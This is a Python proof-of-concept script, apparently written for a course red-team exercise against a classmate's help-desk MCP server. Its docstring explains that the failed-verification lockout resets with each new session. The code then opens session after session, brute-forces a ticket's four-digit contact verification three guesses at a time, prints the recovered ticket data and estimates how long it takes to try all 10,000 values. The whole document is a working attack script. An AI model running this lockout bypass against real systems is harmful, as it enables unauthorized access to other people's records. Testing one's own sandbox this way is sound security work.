"""TrailGuard AI -> Beldesk, attack A1 (tools / MCP): guess a ticket's contact digits across sessions.

get_ticket_status locks after 3 failed verifications, but the counter lives in the server
process (ToolContext.failed_verifications). A new MCP session starts a new process with a
fresh counter, so a client can keep guessing: 3 guesses per session, 10,000 possible values.

Runs only against Beldesk's own in-memory sandbox (fresh seed every start). No model is used.

    cd AI390                       # their repo, branch week5
    python /path/to/a1_ticket_bruteforce.py --ticket YV-2026-000001 --start 4800 --sessions 10
"""
import argparse
import asyncio
import json
import sys
import time
from pathlib import Path

from mcp import Client, StdioServerParameters

ROOT = Path.cwd()


async def one_session(ticket, guesses):
    """Open a fresh stdio session, try up to 3 guesses, return (found, results)."""
    server = StdioServerParameters(command=sys.executable, args=["-B", "-m", "src.mcp_server"], cwd=ROOT)
    results = []
    async with Client(server) as client:
        for last4 in guesses:
            out = (await client.call_tool("get_ticket_status",
                                          {"ticket_id": ticket, "contact_last4": last4})).structured_content
            code = (out.get("error") or {}).get("code")
            results.append({"last4": last4, "ok": "result" in out, "error": code})
            if "result" in out:
                return out["result"], results
    return None, results


async def main(args):
    start = time.monotonic()
    log = []
    value = args.start
    for session in range(1, args.sessions + 1):
        guesses = [f"{v % 10000:04d}" for v in range(value, value + 3)]
        value += 3
        found, results = await one_session(args.ticket, guesses)
        log.append({"session": session, "attempts": results})
        print(f"session {session:3d}: " + ", ".join(f"{r['last4']}={'OK' if r['ok'] else r['error']}"
                                                      for r in results))
        if found:
            elapsed = time.monotonic() - start
            print(f"\nFOUND after {session} sessions, {elapsed:.1f} s:\n{json.dumps(found, ensure_ascii=False, indent=2)}")
            break
    elapsed = time.monotonic() - start
    per_session = elapsed / len(log)
    print(f"\n{len(log)} sessions in {elapsed:.1f} s ({per_session:.2f} s per session). "
          f"Worst case for all 10,000 values: {10000 / 3:.0f} sessions = about {10000 / 3 * per_session / 60:.0f} min.")
    if args.out:
        Path(args.out).write_text(json.dumps({"ticket": args.ticket, "start": args.start, "sessions": log,
                                              "found": found, "seconds": round(elapsed, 1)},
                                             ensure_ascii=False, indent=2) + "\n", encoding="utf-8")


if __name__ == "__main__":
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--ticket", default="YV-2026-000001")
    p.add_argument("--start", type=int, default=0, help="First 4-digit value to try")
    p.add_argument("--sessions", type=int, default=20)
    p.add_argument("--out")
    asyncio.run(main(p.parse_args()))
